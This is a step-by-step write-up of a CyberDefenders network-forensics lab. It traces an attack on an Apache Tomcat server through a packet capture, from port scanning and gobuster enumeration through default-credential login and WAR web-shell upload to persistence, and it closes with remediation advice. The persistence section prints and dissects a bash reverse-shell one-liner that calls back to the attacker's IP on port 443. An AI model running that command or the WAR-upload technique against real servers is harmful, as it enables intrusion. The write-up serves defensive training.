# Tomcat Takeover (CyberDefenders) — Full Step-by-Step Walkthrough

Two hint-only sources (neither had answers), combined with your confirmed answers. This challenge is structurally different from the last three — it's not credential-theft-via-protocol-abuse (LLMNR poisoning, SMB/NTLM relay), it's a **full attack lifecycle against one specific application**: recon → exploitation → code execution → persistence. That arc is worth noticing, because Q1 through Q8 map cleanly onto the standard cyber kill chain, and recognizing that structure is what lets you predict "what's probably being asked next" in a lab you've never seen before.

Scenario: Apache Tomcat web server compromised. One PCAP, Wireshark (+ NetworkMiner optional).

---

## Q1 — Attacker's IP (14.0.0.120)

### Why port scanning looks the way it does on the wire
A port scan's entire purpose is figuring out, from outside, which ports on a target are listening — without necessarily completing full connections (that's slower and more likely to get logged). The three scan types produce genuinely distinct traffic signatures, which is why Wireshark filters can separate them:

- **TCP Connect scan (`nmap -sT`):** completes the full three-way handshake (SYN → SYN/ACK → ACK) like a normal application would. It's slower and more detectable (fully-formed connections show up in target-side application/OS logs), but it's the only scan type that works without raw-socket/root privileges on the scanning machine — which is why it's the fallback when an attacker doesn't have elevated access on their own scanning box.
- **TCP SYN scan (`nmap -sS`, "half-open" scan):** sends SYN, receives SYN/ACK confirming the port is open, but instead of completing the handshake with ACK, sends RST to tear the connection down immediately. Because the connection never fully establishes, it often doesn't get logged as a "connection" by the target's application layer — this is why it's nicknamed "stealth scanning," though modern IDS/firewalls typically still catch the SYN/RST pattern itself.
- **Window size as a fingerprint:** the write-up's distinction (`tcp.window_size > 1024` for connect scans vs `<= 1024` for SYN scans) comes from how OS scanning tools configure the initial SYN packet. A connect scan is genuinely offering to receive real application data afterward, so the OS sets a normal, larger receive-window advertising real buffer capacity. A SYN scan's SYN packet is purely reconnaissance — the tool has no intention of receiving data — so many scanners configure a minimal window size, since it's functionally irrelevant to a connection that's about to be torn down anyway. This isn't a hard protocol rule, just a common tool-configuration convention, which is why it's a *strong inference*, not an absolute signature.
- **UDP scan:** UDP has no handshake at all, so scanners infer "closed" from an ICMP Type 3 Code 3 ("Destination Unreachable — Port Unreachable") error bounced back by the target's OS. No ICMP error back typically gets interpreted as "open or filtered" (ambiguous, since UDP doesn't have an "I'm open" response the way TCP's SYN/ACK does).

### Why this identifies the attacker specifically, not just "a busy IP"
**[certain]** Normal legitimate traffic to a web server concentrates on one or two ports (80/443, maybe 22 for SSH management). A single source IP making connection attempts (complete or half-open) across a wide, systematic spread of ports is not something a legitimate client does — browsers, API clients, and normal admin tools don't probe port ranges. That breadth-across-ports pattern, visible in `Statistics → Conversations → TCP` sorted by number of distinct destination ports touched from one source, is what isolates `14.0.0.120` as the scanning host rather than just "a high-traffic IP" (a legitimate busy server could also have high packet counts, but not against many different ports).

### Answer: `14.0.0.120`

---

## Q2 — Attacker's city (China)

### Why this step exists at all in a technical investigation
IP geolocation isn't packet analysis — it's OSINT layered on top of what you already extracted. Once you have a suspicious IP, feeding it to a geolocation lookup (IP2Location, iplocation.net, or similar) maps the IP's registered allocation block to an approximate geographic region. This step has nothing to do with Wireshark; it's the same as any other threat-intel enrichment step in a real investigation — you pull an indicator out of technical evidence, then pivot to external context sources to build the fuller incident picture (attribution, threat actor patterns, whether the source region matches expected/blocked traffic for this business).

**[likely]** Worth flagging as a limitation, not just a fact: IP geolocation attribution is approximate and spoofable at the *reporting* level (VPNs, proxies, compromised relay boxes can all put a different apparent origin on traffic) — it tells you where the *IP block* is registered/routed, not necessarily where the human attacker is physically sitting. Useful as an investigative data point, not proof of attribution on its own.

### Answer: `China` (per IP geolocation lookup of 14.0.0.120)

---

## Q3 — Admin panel port (8080)

### Why SYN/ACK responses (not SYN packets) answer "which ports are actually open"
Q1's filters found *scanning activity* — packets sent by the attacker probing. That tells you what was *attempted*, not what was *open*. To find which ports the target actually responded to as available, you need the response side: a `SYN, ACK` packet (`tcp.flags == 0x012`) is the target machine's own confirmation "yes, something is listening here and I'm willing to complete a handshake." Filtering for this flag combination flips your view from "what did the attacker try" to "what did the attacker actually find."

### Why 8080 specifically, and why the challenge title is a legitimate shortcut here
**[certain]** Port 8080 is Apache Tomcat's default HTTP connector port (distinct from 80, which is Tomcat's *possible* but less common production configuration — 8080 is what you get out-of-the-box, and it's extremely common for organizations to never bother changing it). Given the challenge is literally titled "Tomcat Takeover," recognizing 8080 as Tomcat's default is a legitimate piece of prior knowledge to bring in, not a lucky guess — the write-up's own advice ("the clue lies in the title") is sound methodology, not shortcut-taking. Confirming it technically (rather than assuming) means filtering `tcp.port == 8080 and http` and verifying real HTTP application traffic (not just an open TCP port with nothing behind it) rides on that port — an open port alone doesn't prove a web admin panel lives there; you need the HTTP layer confirming it.

### Answer: `8080`

---

## Q4 — Enumeration tool (gobuster)

Same mechanism as the RetailBreach case (Q2 there): scanning/enumeration tools tend to self-identify honestly in their `User-Agent` header, because there's no reason for a CLI pentesting tool to impersonate a browser during a directory-brute-force run.

### Steps and why
1. Filter `http.user_agent` — restricts the view to only packets where a User-Agent field is present at all, cutting out everything else (TCP handshakes, non-HTTP traffic, HTTP responses which don't carry a request's User-Agent).
2. Apply User-Agent as a column (right-click the field → Apply as Column) — this is a Wireshark workflow trick, not a filter: it lets you scan a whole list of packets for anomalies at a glance instead of opening each packet's detail pane individually. Useful any time you're hunting for "the one weird value in a long list."
3. Scrolling the list, one User-Agent string stands out from normal browser strings: `gobuster/x.x` (same tool as RetailBreach, different challenge, same author-honesty behavior).

### Answer: `gobuster`

---

## Q5 — Discovered admin directory (/manager)

### Why frame-number bounding matters here
Gobuster's brute-force run generates a *lot* of requests — most return 404 (directory/file doesn't exist), and you only care about the handful that don't. Two things combine to make this findable efficiently:

1. **Bounding by frame number** (`frame.number > X and frame.number < Y`, using the first/last frame of the gobuster run identified via the User-Agent filter) — this scopes your search window to exactly the enumeration activity's timeframe, rather than searching the entire capture.
2. **Excluding 404s** (`http.response.code != 404`) — inverts the noise ratio. Instead of scrolling past hundreds of "not found" responses to spot the rare success, you're left with only the handful of paths that actually returned something (200 OK, or other non-404 codes like 302 redirects, which can also indicate a real path requiring authentication).

### Why /manager specifically is significant for Tomcat
**[certain]** `/manager` is Apache Tomcat's built-in web application manager — a legitimate administrative interface bundled with default Tomcat installs, used to deploy, undeploy, start, and stop web applications (WAR files) without shell access to the server. It's an extremely well-known, high-value target specifically *because* it exists in most default installs and, when protected only by weak/default credentials, gives an attacker a supported, built-in mechanism to deploy arbitrary code (see Q7) — no separate exploit needed. This is the same "legitimate feature, weaponized" pattern from PsExec: Tomcat Manager isn't a bug, it's a feature designed for administrators, being used by someone who isn't one.

### Answer: `/manager`

---

## Q6 — Successful login (admin:tomcat)

### Why HTTP Basic Auth shows credentials in a filterable field
Tomcat Manager, out of the box, is protected by **HTTP Basic Authentication** — a scheme where the client sends credentials as a base64-encoded `username:password` string inside an `Authorization` header on every request, rather than a session-cookie-based login flow. Base64 is encoding, not encryption — trivially reversible, not a security control — so anyone who can see the raw HTTP traffic (i.e., you, in this PCAP) can read the attempted credentials directly.

### Steps and why
1. Filter `http.authorization` — isolates only requests carrying this header, i.e., only the actual brute-force login attempts, filtering out all the earlier enumeration/scanning noise entirely.
2. Because this is a *brute-force* (many attempts, one intended success), you need to distinguish which attempt actually worked. Basic Auth failures return `401 Unauthorized`; the successful attempt gets a different response code (typically `200 OK`, since a successful Manager login serves the actual management interface page next).
3. Bounding by frame number again (first/last frame of the brute-force burst) narrows to just this credential-guessing window, and cross-referencing which specific request got a non-401 response identifies the winning pair.
4. Decoding that request's Basic Auth header (Wireshark auto-decodes this in the packet detail pane; you don't need to manually base64-decode it) reveals `admin:tomcat`.

**Why `admin:tomcat` being the answer isn't surprising, and is itself a finding worth flagging in a report:** this is Apache Tomcat's own historically-documented default credential pair for the Manager application in older/misconfigured installs. A successful brute-force landing on the *default* credential — rather than something genuinely guessed via a large wordlist — means the actual root cause here isn't "weak password," it's "administrator never changed the out-of-box default." That's a meaningfully different remediation message: rotating to a stronger password matters less than the underlying process failure of not changing defaults during deployment.

### Answer: `admin:tomcat`

---

## Q7 — Uploaded malicious file (JXQOZY.war)

### Why WAR file upload equals remote code execution on Tomcat specifically
This is the step that turns "attacker has valid Manager credentials" into "attacker has arbitrary code execution on the server," and it's worth understanding exactly why, because it's Tomcat-specific mechanics, not a generic file-upload vulnerability:

A **WAR file** (Web Application Archive) is Tomcat's standard deployable unit — it's literally a ZIP archive (which is why the Medium write-up's file-signature check `50 4b 03 04` — the standard ZIP/PKZIP magic bytes — matched, despite the uploaded filename claiming a different extension) containing compiled Java classes, JSP files, and a deployment descriptor. The Tomcat Manager application's *entire designed purpose* is accepting WAR file uploads and automatically deploying them as live, running web applications — extracting the archive and making its contents immediately servable and executable. This is not a bug being exploited; it's the Manager app doing exactly its intended job for someone it (wrongly) trusts as an administrator.

Once deployed, any JSP file inside the WAR executes with the same privileges as the Tomcat service itself — so an attacker packages a WAR whose payload is a **JSP web shell** (a page that takes commands via HTTP parameters and executes them on the underlying OS), uploads it via Manager, and now has a URL they can hit to run arbitrary commands. This is the direct mechanism that produces Q8's reverse shell.

**Why the mismatched file extension noted in the Medium source matters:** if the actual uploaded filename doesn't end in `.war` (the write-up notes the file signature contradicts the apparent extension), that's the attacker attempting to disguise the upload from any naive extension-based filtering or logging — a weak defensive control (checking file extension alone, rather than validating actual file content/magic bytes) would have been bypassed by exactly this trick.

### Answer: `JXQOZY.war`

---

## Q8 — Persistence command (`/bin/bash -c 'bash -i >& /dev/tcp/14.0.0.120/443 0>&1'`)

### Why this exact command is a reverse shell, broken down piece by piece
This is one of the most common Linux one-liner reverse shells, and it's worth fully decoding rather than just recognizing the shape of it:

- `bash -i` — starts an **interactive** bash shell (the `-i` flag matters: a non-interactive shell wouldn't give the attacker a usable prompt-driven session).
- `>&` — redirects both stdout *and* stderr together to whatever follows. This is a bash-specific shorthand; it ensures error messages from commands the attacker runs are also sent back over the connection, not just normal output (without this, the attacker would see command results but silently lose error output, making the shell much harder to use).
- `/dev/tcp/14.0.0.120/443` — this isn't a real file; it's bash's **built-in TCP pseudo-device** feature (a bash-specific extension, not a real filesystem device most other shells lack). Writing to or reading from this path silently opens a real TCP socket to the given IP and port. This lets the entire reverse shell be built from bash built-ins alone — no `nc` (netcat) or other external binary required, which matters because it means the attack doesn't depend on netcat being installed on the target, and it won't show up in process listings the way spawning a separate `nc` process would.
- `0>&1` — redirects file descriptor 0 (stdin) to the same destination as file descriptor 1 (stdout, which was already redirected to the TCP socket in the first step). This completes the loop: input the attacker sends over that TCP connection becomes the shell's stdin (commands to run), while stdout/stderr going back over the same connection becomes what the attacker sees.
- **Net effect:** the compromised server initiates an *outbound* connection back to the attacker's own listening IP/port (`14.0.0.120:443`), and that connection becomes a fully interactive bash session for the attacker.

**Why port 443 specifically, and why this is a deliberate evasion choice, not a random pick:** port 443 is normally HTTPS. Outbound firewall rules on corporate networks are frequently much more permissive for 443 than for arbitrary high ports, on the (flawed) assumption that "outbound HTTPS is just normal web browsing traffic, let it through." Choosing 443 for a reverse-shell callback (even though the traffic itself is plain bash-shell data, not actual TLS/HTTPS) is a common attacker technique to blend in with expected outbound-firewall-allowed traffic and reduce the chance of the connection itself being blocked or flagged by port-based egress filtering.

**Why this is specifically about *persistence*, tying back to the question's framing:** the question specifically asks about the command "scheduled to run to maintain their presence" — meaning this command wasn't just run once interactively, but installed (e.g., via a cron job, or written into a startup script) so that even if the original shell session drops, the compromised machine will periodically re-establish this same callback connection on its own, giving the attacker durable, repeatable access rather than a single one-shot foothold.

### Answer: `/bin/bash -c 'bash -i >& /dev/tcp/14.0.0.120/443 0>&1'`

---

## Full attack chain, tied together

1. **Reconnaissance (port scan):** `14.0.0.120` (geolocated to China) systematically probes multiple ports on the target, discovering `8080` (Tomcat's default HTTP port) is open.
2. **Application fingerprinting:** attacker confirms real HTTP/Tomcat service on 8080, then runs `gobuster` to enumerate directories/files, discovering the `/manager` administrative interface.
3. **Credential attack:** Basic Auth brute-force against Manager succeeds — but only because it lands on Tomcat's own out-of-box default credential (`admin:tomcat`), not a genuinely cracked strong password.
4. **Code execution via legitimate feature abuse:** using valid Manager credentials, attacker uploads `JXQOZY.war` — a disguised JSP web shell packaged as a deployable Tomcat application, exploiting Manager's *intended* deploy functionality rather than any bug.
5. **Reverse shell:** the deployed web shell is used to execute a bash one-liner that opens an outbound connection back to the attacker's own machine on port 443 (chosen to blend in with permitted HTTPS egress), giving the attacker an interactive shell.
6. **Persistence:** that reverse-shell command is scheduled to re-run automatically, ensuring the attacker's access survives service restarts or a dropped connection.

**Remediation, tied to root cause at each stage (worth building yourself, since neither source spells this out as a section):**
- Stage 1–2 aren't preventable outright (scanning happens to everything internet-facing) but are detectable — a SOC watching for the SYN/window-size scan pattern from Q1 could have alerted *before* any compromise occurred.
- Stage 3 is the real root-cause failure: default credentials left unchanged. This is a process/deployment-checklist failure, not a technical vulnerability — Tomcat doesn't force credential rotation on install.
- Stage 4 argues for restricting Manager access by source IP/network (it should never be reachable from the general internet, only from an internal admin subnet or VPN) and validating uploaded file content rather than trusting extensions.
- Stage 5–6 argue for **egress filtering** (outbound connections should be scrutinized too, not just inbound — a server that never legitimately makes outbound connections to arbitrary IPs shouldn't be allowed to) and EDR/behavioral monitoring that would flag a web-server process spawning an interactive bash shell, which is anomalous regardless of what port the connection uses.
